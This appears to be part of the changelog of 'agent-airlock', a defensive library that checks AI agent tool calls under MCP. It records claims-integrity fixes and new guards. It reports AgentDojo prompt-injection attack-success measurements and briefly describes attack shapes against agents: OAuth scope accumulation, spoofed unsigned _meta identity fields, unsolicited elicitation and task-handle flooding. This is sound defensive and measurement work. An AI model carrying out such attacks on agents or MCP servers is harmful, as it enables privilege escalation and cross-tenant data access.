- **A roadmap, because zero open issues and no ROADMAP read as abandoned.** `ROADMAP.md` promotes three gaps this README already states about itself (no MCP conformance suite has been run, the AgentDojo bound-vs-realised gap, the OWASP ASI04 Partial row) into a Now / Next / Later list, one `roadmap`-labelled GitHub issue per item, linked from the contributing section. No invented items.

## [0.8.63] - 2026-08-02 — "Interop spec for OpenID AIIM, and the AgentDojo gap gets a heading"

Docs and one README section; no runtime change.

### Added

- **An interop specification a partner can actually drive.** `docs/interop/openid-aiim-2026.md`
  states which MCP revisions airlock accepts (read from `SUPPORTED_PROTOCOL_VERSIONS`, not
  typed), the exact request shape and deny behaviour on the wire, and a precise scope line:
  airlock constrains tool calls, it is not an authorization server and it issues no tokens.
  Written for the OpenID Foundation AIIM Community Group MCP interop event, commit-by
  2026-08-10. A guard test (`tests/test_interop_doc.py`) ties the doc's revision list to the
  code so the two cannot drift. `docs/interop/CONFORMANCE-SCOPE.md` keeps the position the
  0.8.61 entry already takes — no MCP conformance suite has been run, so the claim strength
  stays "implements" / "targets", never "conformant".

### Changed

- **The AgentDojo gap moved out of a footnote.** The 86.0% deterministic bound and the
  45% → 10% model-in-the-loop reduction disagree, and that disagreement is the honest
  result. It now has its own subsection under the benchmark table instead of an italic line
  beneath it.

## [0.8.62] - 2026-08-02 — "Claims-integrity: registry summary + honest test count"

Two claims-integrity fixes on the highest-traffic surfaces. No runtime or public-API
change.

### Fixed

- **The PyPI one-line summary made an unqualified "zero-dep" claim.** `pyproject.toml`'s
  `description` (byte-identical to the registry `info.summary`) read "…in-process,
  zero-dep." The qualifier that makes that defensible — the `[^deps]` footnote noting the
  env-marked `tomli` 3.10 backport — lives in README.md 158 lines below the claim and does
  not exist on the registry page at all, so the highest-traffic surface read as an
  unqualified zero-dependency claim over two real installs. The summary now says
  **"Pydantic-only"** — true standalone, no footnote needed. The README line 1463 table
  row and its `[^deps]` footnote are unchanged (correct in context). Guard:
  `tests/test_public_metadata.py::test_summary_makes_no_unqualified_zero_dep_claim`.
- **The headline test count silently excluded twelve tests.** The README TEST-BADGE block
  (the "source of truth") showed only the coverage-run count: `--ignore=tests/benchmarks`
  drops 8 benchmark tests and `-m 'not docker'` deselects 4, and the headline never said
  so. `scripts/update_test_badge.py` now renders the **true total** (a second,
  unfiltered `--collect-only`) plus an explicit note of what is excluded from the coverage
  run and why (benchmarks aren't correctness tests; docker-marked need a daemon). New
  guard `tests/test_badge_test_count_honesty.py` ties the headline to a fresh collect so
  the number cannot drift back.

## [0.8.61] - 2026-08-01 — "MCP 2026-07-28 is ratified"

Two correctness fixes tied to MCP `2026-07-28` becoming the ratified current
revision. No airlock guard behaviour or public-API signature was weakened: the
transport validator now accepts the current revision it had been wrongly
rejecting, and the `_meta` trust guard now fires on the namespaced wire keys it
had been silently missing. airlock still makes no conformance claim.

### Fixed

- **The transport validator rejected conformant current-revision traffic.** MCP
  `2026-07-28` was ratified as the current revision
  (`/specification/latest` 307-redirects to `/specification/2026-07-28`; release
  `prerelease: false`, published 2026-07-28T16:47:49Z — verified 2026-08-01), but
  `mcp_spec` still cited the earlier `2026-07-28-RC` prerelease tag and pinned the
  `MCP-Protocol-Version` header to the now-legacy `2025-11-25`, so
  `validate_streamable_http_request` raised `MCPTransportError` on a wire header of
  `MCP-Protocol-Version: 2026-07-28` — rejecting standards-conformant traffic. This
  is a **correctness fix**, not a feature: `PROTOCOL_VERSION` is now `2026-07-28`,
  the header check accepts a supported set (new `SUPPORTED_PROTOCOL_VERSIONS =
  ("2026-07-28", "2025-11-25")` — current plus legacy interop), an unsupported
  version is rejected with an `UnsupportedProtocolVersionError`-shaped message
  naming the supported list, and `SPEC_REVISIONS` records the spec's own
  terminology (`2026-07-28` → `current`, `2025-11-25` → `legacy`). The three
  SEP-2243 blog-RC source links were re-attributed to the ratified spec; the
  verbatim quotes are unchanged. **airlock still makes no conformance claim** — no
  conformance suite has been run. (The revision guard's own docstring had recorded
  running the `/specification/latest` check and asserting the opposite; the check
  was right, it just needed re-running.)
- **`MetaPin` never fired on real 2026-07-28 wire traffic.** The reserved
  identity/capability fields the spec puts in `_meta` arrive **namespaced** —
  `io.modelcontextprotocol/protocolVersion` (required on every client request),
  `io.modelcontextprotocol/clientInfo`, `io.modelcontextprotocol/clientCapabilities`
  (required) — but `meta_trust` resolved only **bare** keys, so a pin disagreement
  carried under the conformant namespaced key silently passed: a no-op guard. Field
  resolution is now prefix-aware — it prefers the `io.modelcontextprotocol/` form,
  falls back to other reserved prefixes and then the bare key — and a new
  `meta_reserved_key_shadowed` rejection fails closed when a bare key and a namespaced
  reserved key (or two reserved prefixes) resolve to the same short name but differ
  literally. The reservation rule follows the spec verbatim ("any prefix whose second
  label is `modelcontextprotocol` or `mcp`"), so `com.mcp.tools/` is reserved while
  `com.example.mcp/` is not. Because 2026-07-28 removed the handshake, these unsigned
  per-request fields are now the only identity/capability channel — the surface that
  matters. Guards, audit-event shapes, and the Pydantic-only core are unchanged.

## [0.8.60] - 2026-07-31 — "Measured: the AgentDojo model-in-the-loop ASR"

Item 1 is a **measurement**, not a feature: the real model-in-the-loop AgentDojo
ASR (45% → 10% with airlock) now sits in the README next to the deterministic
86% upper bound, and the harness bugs found while running it are fixed. Item 2
removes two dead artifacts. No airlock runtime or core behaviour changed.

### Measured — the AgentDojo model-in-the-loop ASR the README's "needs a key" caveat had only promised

Ran the real model-in-the-loop AgentDojo pass that the harness had described but
never executed. Against `gpt-4o-mini-2024-07-18` (AgentDojo `v1.2.1`,
`tool_knowledge` attack, a 60-attacked-trajectory subset across all four suites),
airlock cuts attack-success-rate **45% → 10%** (−35pp; airlock ASR 95% Wilson CI
[5%, 20%]) at a **+10pp** benign-utility cost. Published next to the existing
deterministic upper bound (**86.0%**, 524/609); the ~51pp gap between "target
call blockable" and "attack prevented in the loop" is stated as the finding, not
hidden. The README benchmark table now carries the real number instead of the
"needs a key" caveat. **No airlock runtime or core behaviour changed — this is a
measurement, not a feature.**

Executing the `--model` path (never run before) surfaced three latent bugs in
`benchmarks/agentdojo/run.py`, all fixed:

- the pipeline name overwrote the model identity, so the attack's
  `get_model_name_from_pipeline()` raised before any API call;
- `logdir=None` hit agentdojo 0.1.x's `NullLogger.logdir`, crashing pre-API;
- the model path scoped a suite-wide-union policy while Result 1 is per-task — an
  apples-to-oranges comparison; reworked to per-task least-privilege so both
  results measure the same defense.

Also added to the harness: a Wilson score interval and benign false-positive-rate
reporting (a block rate without an FPR is not interpretable), and `--logdir` /
`--suites` for cached resume and per-suite runs.

### Removed — dead artifacts

- `releases/v0.5.6.md` and `releases/v0.5.7.md` — orphaned standalone release
  notes superseded by `CHANGELOG.md`; deleted (only historical CHANGELOG prose
  referenced them, left intact).
- `docs/regulatory/archive/nist-ai-rmf-v2-comment-2026.md` — a lone-file
  "archive" is clutter; moved to `docs/nist-ai-rmf-v2-comment-2026.md` with a
  drafted-never-submitted header, the empty `regulatory/` tree removed, and the
  README link plus the self-branding-scan exclusion updated to the new path.

## [0.8.59] - 2026-07-30 — "Claims-integrity #3: the zero-core-dependency claim is now true"

A third claims-integrity pass. It repairs the single highest-traffic untrue
claim on the repo — a zero-core-dependency pitch that a bare `pip install`
disproved — by making it true. It changes the packaging surface (one runtime
dependency moves to an extra) but no detection logic, guard behaviour, or public
API.

### Fixed — the zero-core-dependency claim is now true (structlog moved to an extra)

Through v0.8.58, `pip install agent-airlock` pulled `structlog` — an
unconditional entry in `pyproject.toml` `[project].dependencies` — while every
public surface (the README subtitle and its `Core dependencies: 0` metric, the
PyPI `description`) advertised a zero-dependency, Pydantic-only core. A
five-second `pip install` disproved the highest-traffic claim on the repo. This
release makes the claim true rather than dropping it. **No detection logic,
guard behaviour, or public API changed.**

- **`structlog` is no longer a core runtime dependency.** It moved out of
  `[project].dependencies` — now Pydantic plus the environment-marked `tomli`
  3.10 stdlib backport only — into a new `logging` optional-dependency extra,
  and into the `dev` and `all` extras so CI and full installs exercise the real
  dependency unchanged.
- **New `src/agent_airlock/_log.py` shim.** The core logs through
  `from ._log import structlog`, which re-exports the real module when it is
  installed and otherwise falls back to a tiny stdlib-`logging`-backed shim that
  accepts structlog's keyword-event call form. The `import structlog` line in
  109 modules was rewritten to the shim import; every `structlog.get_logger(...)`
  / `configure(...)` call site is byte-identical.
- **README stays honest under scrutiny.** The `Zero core dependencies` subtitle
  (line 10) and the `Core dependencies: 0 (Pydantic only)` metric (line 1463)
  keep the claim and gain a footnote naming the 3.10-only `tomli` backport, so
  the number is defensible rather than merely correct.
- **Fenced so it cannot drift again.** Two guards in
  `tests/test_public_metadata.py` — `test_core_dependencies_are_pydantic_only`
  (the unmarked core-distribution set must be exactly `{pydantic}`) and
  `test_readme_core_dependency_count_matches_pyproject` (the README number must
  equal pyproject's beyond-Pydantic count) — plus a new `bare-install` CI job
  that installs with no extras, asserts `structlog` is absent, and imports the
  core through the shim. Nothing read `[project].dependencies` before, which is
  why this drifted silently for 24 releases.

## [0.8.58] - 2026-07-29 — "Claims-integrity #2: security contact, preset registry, OWASP MCP mapping, CVE count, de-branding"

A second claims-integrity pass. Most items repair a **published, untrue claim**;
two touch runtime/CI behaviour — `list_active()` now enumerates every shipped
preset (it dropped ten), and the CI coverage floor now enforces the declared 82%.
No detection logic or guard behaviour changed.

### Fixed

- **`SECURITY.md` advertised a fake reporting contact.** The vulnerability-reporting
  address was `sattyamjain@example.com` (an RFC-2606 reserved domain nobody reads)
  and the supported-versions table still listed only `0.1.x` while the package
  ships `0.8.x`. Both `SECURITY.md` and `docs/SECURITY.md` now point at GitHub
  Security Advisories + the real maintainer email, and the table declares the
  actual policy (`0.8.x` supported, `< 0.8.0` unsupported). Guard:
  `test_security_docs_publish_no_example_com_contact`.
- **`policy_presets.list_active()` under-counted itself.** Calling itself the
  "single source of truth", it discovered presets by a name-suffix heuristic and
  silently dropped ten shipped, `__all__`-exported factories with off-pattern
  names (`lan_unauth_mcp_guard`, `apply_india_dpdp_2023`,
  `mobile_mcp_intent_guard_2026_05`, `oauth_state_injection_guard`,
  `high_value_action_deny_by_default`, and five CVE presets), so `airlock graph`
  and the OWASP matrix under-counted the shipped surface. Replaced with an
  explicit `@preset` registry (public signature and `list[PresetMeta]` return type
  unchanged); it now returns **71** (was 61). Seven `mcp_*_2026_07_defaults`
  spec-guard factories that the heuristic picked up but `__all__` never exported
  were added to `__all__`. Guard: `test_all_exported_zero_arg_presets_are_registered`.
- **README claimed the OWASP MCP Top 10 was "covered end-to-end by the
  `OWASP_MCP_TOP_10_2026` policy preset"** while the mapping table listed only 7 of
  10 and the single preset covers only the policy-layer subset. The lead claim is
  rewritten (the preset is the policy layer; other modules cover the rest), the
  table is completed to all 10 rows with the authoritative OWASP titles and a
  Full/Partial status column, and two mis-tagged CVE rows are corrected (SSRF is
  not a standalone MCP category → ASI02; the tool-output guard → MCP06 Intent Flow
  Subversion, not MCP08). Guard: `TestMcpTopTenMapping`.
- **Three surfaces disagreed on the CVE-regression count** — README ASI04 "11+ CVEs
  tracked", marketplace "30 CVE regression tests", and 37 real modules in
  `tests/cves/`. Counted programmatically (every `tests/cves/test_*.py` except the
  internal Metis corpus = **37**) and fenced both surfaces to it. Guard:
  `test_cve_count_is_honest`.
- **Coverage floor disagreed with itself.** `pyproject.toml` set `fail_under = 82`
  but `ci.yml` passed `--cov-fail-under=80`, which overrides the config on the CI
  run — so CI enforced 80 while the config and marketplace claimed different
  numbers. CI now enforces 82 (full-suite coverage is 86.66%); the marketplace
  proof point reads "floor 82%". Guard: `test_coverage_floor_is_consistent`.

### Changed

- **Dropped the residual "firewall" self-branding** from the shipped `airlock
  verify` CLI copy, two source-module docstrings, a benchmark README, and a launch
  draft — rewritten onto the tool-call contract / least-privilege wedge. Naming
  third-party firewalls (LlamaFirewall, Invariant, Cloudflare/Docker/Azure
  gateways) stays legal. The self-branding guard now covers shipped CLI copy and
  `docs/`, not just the manifests
  (`test_cli_copy_never_says_firewall`,
  `test_shipped_source_and_docs_do_not_self_brand_as_firewall`).
- **Archived the unfiled NIST AI RMF v2.0 public comment.** Its seven-week window
  (opened 2026-04-18) closed ~2026-06-06 without submission, so the draft moved to
  `docs/regulatory/archive/` and is re-marked "ARCHIVED — NOT FILED".

## [0.8.57] - 2026-07-28 — "Published-claims integrity: manifests, spec-status provenance, OWASP coverage matrix"

Claims-integrity pass. Every item repairs a **published, untrue claim** — **no
detection logic, guard, preset, or runtime behaviour changed**. The 2026-07-28 MCP
guards target a spec **release candidate**, not a ratified revision.

### Fixed

- **`.claude-plugin/plugin.json` advertised `version: 0.5.0` while the package shipped
  `0.8.56`** — the published Claude-plugin listing lied about its own version for four
  minor releases. Now pinned to `agent_airlock.__version__` and guarded by
  `tests/test_marketplace_metadata.py::test_plugin_version_matches_package` (the guard
  that would have caught this three months ago).
- **`plugin.json` `install.extras` listed 5 extras against 13 shipped** — re-derived the
  full map from `pyproject.toml` (bench, sandbox, modal, mcp, claude-agent, model-armor,
  console, redis, crypto, attested, pydantic-ai, crewai, all).
- **`.claude-plugin/marketplace.json` proof-points were all materially stale** — "2000
  tests / 80% coverage floor", "9 CVE" (against 30 `tests/cves/test_cve_*.py` regression
  modules), and "31 presets" (against 61 live `policy_presets.list_active()` factories).
  Restated from the repo (the generated README TEST-BADGE, the CVE regression modules,
  and the real registry API); both count claims are now **two-sided** gated — no
  over-claim AND no silent >10% under-claim.
- **`pyproject.toml` shipped an `example.com` author email in published PyPI metadata** —
  replaced `sattyamjain@example.com` with the real maintainer address.
- **`owasp_agentic_coverage` advertised the OWASP *Agentic* Top-10 but shipped only the
  *LLM* Top-10** — the package `__init__` claimed a "OWASP Agentic Top-10 coverage
  matrix" while `coverage.yaml` held LLM01–LLM10 against the LLM-top-10 spec URL. Added
  `agentic_coverage.yaml` (ASI01–ASI10, each row mapped to an importable guard module, a
  live `list_active()` preset, and an on-disk test), rendered to
  `docs/owasp-agentic-2026-coverage.md` with a regenerate-and-diff gate.
- **Two 404 references in `owasp_agentic_coverage`** — the `__init__` docstring cited
  `.github/workflows/owasp_coverage_gate.yml.sample` (real path
  `docs/security/owasp-coverage-gate-ci.yml.sample`) and README linked a non-existent
  `docs/owasp-agentic-2026-coverage.md` (now generated). Also fixed a broken `test_path`
  in `coverage.yaml` (LLM10 → `tests/test_model_tier_budget.py`) and refreshed every
  re-verified `last_verified` date (all were ~91 days stale).

### Changed

- **Dropped the last "firewall" self-branding from the published manifests** —
  `plugin.json` summary/description/keywords and `marketplace.json` tagline now use the
  shipped v0.8.55 wedge ("a deny-by-default type-checker and contract layer … the
  in-process check that runs beneath your MCP gateway"). A new test scans only the
  self-describing fields so "firewall" cannot creep back (naming other people's
  firewalls/gateways stays legal).
- **Stated MCP spec-revision provenance explicitly** — `mcp_spec/__init__.py` now
  separates what is implemented against the **ratified 2025-11-25** revision from what
  targets the **2026-07-28 release candidate** (release tag `2026-07-28-RC`,
  `prerelease: true`, published 2026-05-29, verified 2026-07-28). New `SPEC_REVISIONS`
  constant (re-exported at top level); `PROTOCOL_VERSION` stays `2025-11-25`. README's
  OWASP MCP Top-10 table gained a caveat that the 2026-07-28 guards are
  forward-compatible hardening, **not a conformance claim**.

### Removed

- **The abandoned "v0.5.0 April 2026" launch pack and the "Operation Enterprise Firewall"
  plan** — deleted `.claude/plans/v0.4.0-enterprise-plan.md` (whose stated goal,
  "Transform from 'Security Library' to 'Default Agent Firewall'", contradicted the
  100%-OSS, no-paid-tier positioning) and the stale `docs/launch/` launch-mechanics pages
  (`index`, `announcement`, `readiness-checklist`, `faq`, `rollback`) plus their mkdocs
  nav. Reusable distribution content (`distribution-submissions.md`,
  `show-hn-tool-call-validation.md`) is kept and still linked from `docs/DISTRIBUTION.md`.

## [0.8.56] - 2026-07-27 — "Unified `airlock` CLI dispatcher + AgentDojo defense numbers (all 4 suites)"

Two things ship together in 0.8.56: the unified `airlock` command-line dispatcher (the
deferred CLI work the `pyproject.toml` comments had promised) and the AgentDojo defense
numbers. The dispatcher touches `src/agent_airlock/cli/` (a new `__main__.py` + three
mains normalized); every existing flag, exit code, and `python -m` invocation is
preserved. The AgentDojo half is `benchmarks/agentdojo/` + docs, and `benchmarks/` is not
in the published wheel.

### Added — unified `airlock` CLI

- **feat(cli): a single `airlock` console script fronts every `agent_airlock.cli`
  subcommand in space-form.** New `agent_airlock/cli/__main__.py` dispatcher, wired as
  `airlock = "agent_airlock.cli.__main__:main"`. The docs have promised
  `airlock scan-tools` / `airlock doctor` / `airlock corpus-bench` for releases; this is
  the entry point that makes them real.
  - Each subcommand delegates to the target module's own `main(argv)` — the dispatcher
    **never re-declares a subcommand's flags** — so `airlock <cmd> ...` and
    `python -m agent_airlock.cli.<name> ...` accept identical options. That equivalence is
    pinned per-subcommand in `tests/test_cli_dispatcher.py`, which also fails if a new CLI
    module ships without a registered subcommand.
  - `airlock` with no args prints the subcommand list with one-line descriptions and exits
    0; `airlock <unknown>` exits non-zero with a pointer to `airlock --help`. Subcommand
    modules are imported **lazily**, so an optional-extra command (`console`) never breaks
    the top-level listing.
  - The three hyphenated scripts (`airlock-explain`, `airlock-conformance`,
    `airlock-scan-tools`) are **kept as aliases** — nothing documented breaks.
  - `doctor`, `verify`, and `egress-bench` mains were normalized to `main(argv) -> int`
    with argparse (gaining a proper `--help`) while preserving their exact flags and exit
    codes; `egress-bench` is now runnable via `python -m` for the first time.
  - Removed the two "deferred PR" apology comments from `pyproject.toml` — the limitation
    they documented no longer exists.
- **ci: release-hygiene guard so a declared version can't linger untagged.** New
  `scripts/check_version_tagged.py` + a `version-tag-guard` CI job (main pushes, full
  history) fail when `pyproject.toml`'s version has no matching `vX.Y.Z` tag more than one
  commit past the bump. This repo carried `0.8.56` on `main` **untagged for two days**
  while it held the AgentDojo benchmark; this turns that state red.

### Added / Changed — AgentDojo defense numbers

- **bench(agentdojo): publish airlock's AgentDojo defense numbers across all 4 suites.**
  The deterministic block-coverage harness now runs the full AgentDojo suite set
  (workspace, banking, travel, slack; benchmark `v1.2.1`) under the `tool_knowledge`
  attack, up from the earlier workspace+banking subset. Real, reproducible, offline:
  **524/609 injection→task target tool-calls blocked = 86.0%** (workspace 92.5%, travel
  95.0%, slack 81.9%, banking 70.8%) — a deterministic **upper bound on ASR reduction**,
  explicitly **not** the model-in-the-loop ASR. `benchmarks/agentdojo/RESULTS.md` now
  separates Result 1 (deterministic) from Result 2 (model-in-the-loop), reports the
  honest misses (a suite-wide allow-list catches 0% on banking, where injections abuse a
  *legitimate* tool), and cross-links the gateway wedge (which injection classes a native
  MCP gateway forwards that airlock's contract layer denies). New README **Benchmarks:
  AgentDojo** section.
- **fix(bench): repair the AgentDojo model-in-the-loop path against `agentdojo 0.1.35`.**
  `run_model` was stale and would have crashed before spending a cent: `PipelineConfig`
  now requires `model_id` / `system_message*` fields, and `SuiteResults` is a `TypedDict`
  (subscript, not attribute). Fixed both, plus a `--model` run now regenerates the whole
  `RESULTS.md` with a `baseline vs airlock` table (benign utility / utility-under-attack /
  ASR / the defense's utility cost) and a reproducibility stamp (model, agentdojo version,
  date, caps). The `bench` extra stays optional; the airlock core stays zero-dep. Model
  metrics (Result 2) are printed only when a real keyed `--model` run produces them — no
  number is claimed until then.

## [0.8.55] - 2026-07-24 — "Positioning: wedge one-liner + 'where this sits' beneath the gateway"

Positioning + credibility pass. **No functional or behavioral change** — documentation,
the package module docstring, and a version bump only. The runtime, presets, and public
API are byte-for-byte unchanged; the full suite passes untouched.

### Changed

- **docs: reframe the README one-liner and package docstring onto the wedge.** The
  headline is now "*a deny-by-default type-checker and contract layer for AI agent tool
  calls — the in-process check that runs beneath your MCP gateway*", and the
  `agent_airlock` module docstring drops its old "The Pydantic-based Firewall for MCP
  Servers" line for the same framing. "Firewall" is a crowded term that now collides with
  what native MCP gateways and WAFs already do; the wedge is the *payload contract*, one
  layer in.
- **docs: new "Where this sits" section positioning airlock relative to the 2026 gateway /
  agent-identity landscape.** Names the control planes that route + authenticate —
  **Microsoft Entra Agent ID, Databricks Unity AI Gateway, Docker MCP Gateway, Cloudflare,
  AWS**, plus the MCP spec's OAuth resource-server mandate — and draws the boundary: they
  secure *who connects*; airlock validates the *actual tool-call payload* in-process,
  zero-dep, so a malformed or out-of-contract call is denied before it executes. Cites the
  real category-shift stat — **Gartner: 40% of enterprise apps will ship a task-specific AI
  agent by end-2026, up from < 5% in 2025** ([Gartner, Aug 2025](https://www.gartner.com/en/newsroom/press-releases/2025-08-26-gartner-predicts-40-percent-of-enterprise-apps-will-feature-task-specific-ai-agents-by-2026-up-from-less-than-5-percent-in-2025)) —
  as the reason the execution boundary now carries an order-of-magnitude more untrusted
  model-generated traffic.

### Verified (no change required)

- **Placeholder/reserved CVE audit: registry is already clean and guarded.** Re-swept the
  tree for placeholder / reserved / example CVE ids (`99999`, `00000`, `XXXX`, …). The one
  synthetic id the repo ever carried — `CVE-2026-99999` — was removed back in
  [0.8.36](#0836---2026-06-23--placeholder-cve-ci-guard--type-checkercontract-layer-wedge)
  and replaced with a real disclosed CVE. The only two remaining occurrences are the
  CHANGELOG history entry documenting that fix and the regression guard
  (`tests/test_no_placeholder_cves.py`) whose parametrized cases assert the guard's own
  detectors still fire — both are *credibility assets* and are kept intentionally. No
  preset references a placeholder id; `test_registry_actually_cites_real_cves` confirms the
  real anchors are present.

## [0.8.54] - 2026-07-23 — "MCP Tasks (SEP-2663) deny-by-default admission + SEP-2260 elicitation-provenance"

### Added

- **feat(mcp): deny-by-default Tasks (SEP-2663) admission guard — capability gate +
  per-principal quota/TTL.** SEP-2663 finalises **Tasks** as an official extension in the MCP
  **2026-07-28** spec, and a server may return a task *handle* **unsolicited**. This preset is
  the **admission-control** layer above the SEP-1686 lifecycle guard — it **composes** with it
  (reuses `admit_task` / `check_task_op` for the handle→principal/scope binding and
  unsolicited-/foreign-handle rejection), it does not re-implement that logic.
  - `mcp_spec/tasks_admission_guard.py` — `admit_task_gated` / `check_task_op_gated` refuse
    **deny-by-default**: `tasks_capability_not_advertised` when the client never advertised the
    Tasks extension (`{"tasks": {}}` or `{"experimental": {"tasks": {}}}`), `task_quota_exceeded`
    when outstanding tasks exceed `max_outstanding_tasks` **per principal**, and
    `task_ttl_exceeded` when a handle outlives `task_ttl_seconds` (stale handles are swept to free
    a quota slot) — shutting the Akamai hit-and-run task-DoS shape. `TasksAdmissionError`
    subclasses `TaskLifecycleError`, so one `except` catches every Tasks refusal; every decision
    flows through `observability.track_event`.
  - `policy_presets.mcp_tasks_2026_07_28_defaults()` + `MCP_TASKS_2026_07_28` (spec `SEP-2663`,
    `owasp` `MCP07`), discovered by `list_active()`; top-level exported; wired into the **MCP07**
    coverage row. **SEP-2663 is a spec id, not a CVE.**
- **feat(mcp): SEP-2260 elicitation-provenance guard — refuse unsolicited server→client
  requests.** SEP-2260 makes any unsolicited server→client request invalid: a server may only
  raise an elicitation / sampling prompt **within an active client-initiated request window**.
  This is the **provenance** (the *when*) axis, complementary to — not a duplicate of — the
  shipped content classifier `mcp_elicitation_guard_2026_04` (the *what*).
  - `mcp_spec/elicitation_provenance.py` — a per-server `RequestWindow` of the client requests in
    flight. `check_elicitation_solicited(window, *, request_id=None, server_origin="")` is
    **deny-by-default**: refuses `unsolicited_elicitation` when no window is open and
    `foreign_request_window` when the referenced request id is not in flight. Operators mark the
    window with the `client_request_window(window, request_id)` context manager alongside
    `@observe` — no new engine, no new dependency. `ElicitationProvenanceError` carries a
    structured `audit_event`; every decision flows through `observability.track_event`.
  - `policy_presets.mcp_elicitation_provenance_2026_07_defaults()` +
    `MCP_ELICITATION_PROVENANCE_2026_07` (spec `SEP-2260`, `owasp` `MCP07`), discovered by
    `list_active()`; top-level exported; wired into the **MCP07** coverage row. **SEP-2260 is a
    spec id, not a CVE.**
  - Additive — no change to any existing preset. In-process (not a proxy), Pydantic-only,
    zero-dep core.

## [0.8.53] - 2026-07-22 — "MCP Tasks-extension (SEP-1686) lifecycle guard"

### Added

- **feat(policy): MCP Tasks-extension (SEP-1686) lifecycle guard — bind task handle to
  issuing scope, refuse post-scope-change task ops.** The MCP **2026-07-28** Tasks
  extension is call-now / fetch-later: a request returns a task *handle*, polled via
  `tasks/get` / `tasks/update` / `tasks/cancel`. A long-lived handle creates two lifecycle
  risks this preset closes, **deny-by-default** — it **extends** the MCP-2026-07-28 preset
  family (reuses the SEP-2350/2352 scope-change detector; the on-the-wire task schema is
  `mcp_spec.tasks`), it does not re-implement scope logic.
  - `mcp_spec/tasks_lifecycle_guard.py` — a caller-held registry of admitted handles.
    `admit_task(registry, task_id, *, scopes, issuer, principal, expires_at=None)` binds a
    handle at admission to the authorising scope set + principal. `check_task_op(registry,
    method, task_id, *, live_scopes, live_issuer, principal, allow_scope_change=False,
    now=None)` **refuses** a `tasks/get`/`tasks/update`/`tasks/cancel` when the caller's
    current scope set no longer covers the admission scope (**reuses**
    `step_up_scope_guard.verify_scope_unchanged` — scope broadening/narrowing *and* a
    different issuer are refused, RFC 9207 / SEP-2468) or the authorizing token expired;
    and — since `tasks/list` is spec-removed — refuses any op on a handle the principal was
    never admitted for, and `tasks/list` itself (deny-by-default, no cross-task
    enumeration). `TaskLifecycleError` carries a structured `audit_event`; every decision
    flows through `observability.track_event`.
  - `policy_presets.mcp_tasks_lifecycle_2026_07_defaults()` + `MCP_TASKS_LIFECYCLE_2026_07`
    (spec `SEP-1686`, `owasp` `MCP07`), discovered by `list_active()` (CLI / policy-compile
    exposure); top-level exported; wired into the OWASP MCP Top-10 **MCP07** coverage row.
    Additive — no change to any existing preset. In-process (not a proxy), Pydantic-only,
    zero-dep core. **SEP-1686 is a spec id, not a CVE.**

## [0.8.52] - 2026-07-21 — "Step-up scope-accumulation guard (SEP-2350 / SEP-2352)"

### Added

- **feat(policy): refuse tool calls whose authorising scope set changed after admission.**
  Closes a temporal privilege-escalation class from the MCP **2026-07-28** spec proposals
  **SEP-2350** (step-up authorization) and **SEP-2352** (admission-time scope binding).
  Between a tool call being *admitted* (authorised by a scope set from a specific
  authorization server) and *executing*, an agent can complete an OAuth **step-up** that
  grants broader scopes; a server that re-reads the live token then runs the already-admitted
  call under the newly-broadened authority — confused-deputy **scope accumulation**. Composed
  from existing airlock primitives (stdlib set operations + the shipped observability hook;
  no new engine, Pydantic-only core, in-process — not a proxy).
  - `mcp_spec/step_up_scope_guard.py` — `capture_admission_snapshot(tool, *, scopes, issuer)`
    snapshots the exact authorising scope set at admission, bound to the credential's issuing
    authorization server (RFC 9207 `iss`). `verify_scope_unchanged(snapshot, *, live_scopes,
    live_issuer, allow_scope_change=False)` re-checks at execution, **deny-by-default**:
    **broadening** (the primary attack shape) *and* narrowing are refused; a live issuer that
    differs from the admitted one is **always** refused (RFC 9207 / SEP-2468) — a scope from a
    different authorization server can never satisfy another's snapshot. The `allow_scope_change`
    opt-out relaxes only a scope-set change (never the issuer binding), and even the opt-out path
    emits the decision through `observability.track_event`. `ScopeAccumulationError` carries a
    structured `audit_event` (admitted vs live scope set, the delta, and each issuer).
  - `policy_presets.mcp_step_up_scope_2026_07_defaults()` + `MCP_STEP_UP_SCOPE_2026_07` constant
    (spec `SEP-2350/SEP-2352`, deny-by-default), exposing `capture_admission` / `check_execution`.
    Discovered by `list_active()`; exported at the top level. Additive — no change to any
    existing preset. README maps it to OWASP-Agentic **ASI03 Identity and Privilege Abuse**.

## [0.8.51] - 2026-07-20 — "scan-tools SARIF output + agent-audit-kit complementary docs"

### Added

- **feat(scan): `airlock scan-tools --output sarif`.** The static contract checker can now
  emit **SARIF 2.1.0** (`agent_airlock.scan.sarif.to_sarif`) so its findings flow into the
  **GitHub Security tab** (code scanning) and any other SARIF consumer — the same format
  scanners like `agent-audit-kit` speak, so a build-time scan and airlock's runtime-adjacent
  pre-flight surface in one place. Findings map to `SCAN0xx` rules; each result's precise
  locator is the tool name (a SARIF logical location), with a best-effort physical location
  (no line numbers are fabricated). FAIL → `error`, WARN → `warning`.

### Docs

- **README: "Scan then enforce (with `agent-audit-kit`)".** Documents the two-layer story —
  [agent-audit-kit](https://github.com/sattyamjjain/agent-audit-kit) (build/CI/IDE-time static
  scanner: SARIF, GitHub Action, pre-commit, VS Code, CVE feeds) finds unguarded surfaces;
  airlock enforces the contract at runtime. The two stay **separate packages** on purpose
  (airlock's runtime core stays Pydantic-only / zero-dep). No new dependency; airlock does
  not import audit-kit.

## [0.8.50] - 2026-07-20 — "MCP 2026-07-28 `_meta` trust-boundary guard"

### Added

- **feat(mcp-spec): treat the MCP 2026-07-28 `_meta` block as untrusted client input.**
  The final spec moves the client's protocol version, client info, and capabilities into
  an **unsigned** `_meta` object on every request. A server that keys an authorization or
  routing decision off those fields trusts attacker-controlled data — Akamai (2026-06-25):
  "Because these fields lack cryptographic signing, if a server thoughtlessly trusts this
  metadata for routing or authorization decisions, a single malicious request can instantly
  lead to privilege escalation or cross-tenant data access." **This is a trust-boundary
  reading of the 2026-07-28 spec — NOT a SEP id and NOT a CVE.** Composed from existing
  primitives (stdlib mapping traversal, no new engine, Pydantic-only core).
  - `mcp_spec/meta_trust.py` — `validate_meta_trust(request, *, pinned=None)`, **deny-by-
    default**. With a `MetaPin` (out-of-band entitlement: OAuth claim / mTLS identity /
    deployment config), any `_meta` value that disagrees with the pin **fails closed**;
    with no pin, any `_meta` key asserting a capability/role/scope/permission that would
    broaden the call is refused (configurable `escalation_tokens`, operator opts into a
    narrower set). Shape discipline always runs: `_meta` must be a mapping, identity/role
    values must be scalar, keys colliding under case/unicode normalization are refused (a
    confused-deputy vector), and total `_meta` size is capped. `MetaTrustError` carries a
    structured `audit_event` (`event` / `reason` / specifics) matching `HeaderBodyMismatchError`.
